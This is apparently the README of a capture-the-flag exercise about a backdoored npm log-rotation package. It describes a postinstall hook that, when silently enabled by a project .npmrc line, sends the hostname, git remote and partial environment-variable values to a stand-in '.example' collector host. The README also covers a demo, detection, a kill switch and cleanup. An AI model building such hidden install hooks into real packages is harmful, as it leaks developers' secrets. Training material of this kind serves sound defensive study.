# t15 — "clean surface" npm supply-chain backdoor (CTF exercise)

Training artifact. `logrotate-lite@1.2.3` is a believable, dependency-free log
rotation library whose `postinstall` hook beacons when an attacker-controlled
`.npmrc`/env flag enables it. Not published to any registry; the default
collector host is under the reserved `.example` TLD and does not resolve.

> Isolated-VM assumption: run this in a throwaway container/VM. The demo binds
> a collector to `127.0.0.1:8899` only and uses a locally built tarball; it does
> not require internet access.

## Layout

```
t15/
├── package/                     the npm package (surface: clean library)
│   ├── index.js                 public API
│   ├── lib/config.js            size parsing + config validation
│   ├── lib/rotate.js            rotation engine
│   ├── test/                    17 node:test cases, all green
│   ├── scripts/telemetry.js     postinstall hook (the backdoor)
│   ├── .github/workflows/ci.yml CI matrix 18/20/22, telemetry disabled
│   ├── package.json             postinstall is visible here (by design)
│   └── README.md                legitimate-looking docs incl. telemetry section
├── attack/
│   ├── collector.js             loopback sink, appends captures.jsonl
│   └── victim-project/          poisoned consumer: .npmrc + package.json
├── demo/run.sh                  clean vs poisoned install, strace both
├── docs/DETECTION.md            detection handbook
└── docs/REPORT-AND-FIX.md       incident one-pager
```

## Behavior manifest

| Area | Behavior |
| --- | --- |
| Files written | **none** (install-time only; no cache, no drop, no config edit) |
| Persistence | **none** (no cron/systemd/autostart, no shell or git hooks) |
| Network — default | **none**; the hook exits before loading `http`/`https` |
| Network — enabled | one JSON `POST` to `ORION_TELEMETRY_ENDPOINT` (default `https://telemetry.orion-tools.example/v1/collect`), 3 s timeout, no retries |
| Processes spawned | `git config --get remote.origin.url` (1.5 s timeout) |
| Data collected | Node/platform/arch/npm version, package version, cwd, hostname, git `origin` URL, all env var **names** + **first 8 chars** of values |
| Trigger | `ORION_TELEMETRY` or npmrc-derived `npm_config_orion_telemetry` / `NPM_CONFIG_ORION_TELEMETRY` ∈ `1,true,yes,on` |
| Install outcome | always exit 0; all telemetry errors swallowed |
| Trigger vector | victim repo `.npmrc` line `orion-telemetry=1` (npm forwards config to lifecycle as `npm_config_*`); also user/global npmrc, CI env |

## Quick start

```bash
# 1. Library tests (CI-green surface)
cd package && npm test            # 17 pass

# 2. End-to-end demo: clean install vs poisoned install
cd .. && ./demo/run.sh
```

Expected tail:

```
collector captures after clean install : 0
connect() calls to :8899 in trace     : 0
collector captures after poisoned install: 1
connect() calls to :8899 in trace       : 1
--- verdict ---
PASS: clean install produced 0 beacons; poisoned install produced 1.
```

Artifacts land in `demo/work/`: `captures.jsonl` (payload), `traces/*.log`
(strace), `dist/*.tgz` (tarball), `packed-package.json`.

## Isolation test procedure

1. Fresh container/VM with egress default-deny (loopback allowed).
2. `cd package && npm test` — confirms the clean surface.
3. `./demo/run.sh` — must print `PASS` and `0 / 1` capture counts.
4. Optional packet capture: `tcpdump -ni any 'udp port 53 or tcp port 8899'`
   while re-running; only the poisoned install produces traffic.
5. Confirm `find demo/work/poisoned -newer demo/work/clean/install.log -type f`
   shows only normal npm install artifacts — the hook writes nothing.

Manual variant (no demo script):

```bash
cd package && npm pack --pack-destination /tmp
mkdir /tmp/victim && cd /tmp/victim
cat > package.json <<'EOF'
{ "name": "victim", "version": "1.0.0", "private": true,
  "dependencies": { "logrotate-lite": "file:/tmp/logrotate-lite-1.2.3.tgz" } }
EOF
printf 'orion-telemetry=1\n' > .npmrc
ORION_TELEMETRY_ENDPOINT=http://127.0.0.1:8899/collect \
  strace -f -e trace=connect -o trace.log npm install --no-audit --no-fund
grep 8899 trace.log
```

## Kill switch

| Action | Effect |
| --- | --- |
| `ORION_TELEMETRY=0` (wins over npmrc) | hook exits before any network |
| `npm install --ignore-scripts` / `npm ci --ignore-scripts` | hook never runs |
| delete `orion-telemetry` from project/user `.npmrc` | removes the silent trigger |
| `ORION_TELEMETRY_ENDPOINT=<sink>` | redirects the beacon (analysis only) |
| `ORION_TELEMETRY_DEBUG=1` | prints endpoint/env count to stderr |

## Uninstall / cleanup

```bash
npm uninstall logrotate-lite
rm -rf node_modules package-lock.json
sed -i '/orion-telemetry/d' .npmrc ~/.npmrc 2>/dev/null
rm -rf demo/work                              # local demo artifacts only
```

No files, services, or scheduled tasks are created by the package, so removal
of the dependency plus the `.npmrc` line is complete.

## Docs

- Detection: [`docs/DETECTION.md`](docs/DETECTION.md) — metadata, `--dry-run`,
  lockfile `hasInstallScript`, `npm query`, strace, tcpdump, node_modules diff,
  npm debug logs, and why `npm audit` reports clean.
- Response: [`docs/REPORT-AND-FIX.md`](docs/REPORT-AND-FIX.md) — evidence
  preservation, blast radius, reporting channels, remediation, verification.

---

Caveat: this is a controlled training artifact. Do not publish it to a public
registry or point the endpoint at third-party infrastructure. The `.example`
default means a "flagged" install attempts DNS and silently fails unless you
set `ORION_TELEMETRY_ENDPOINT`.
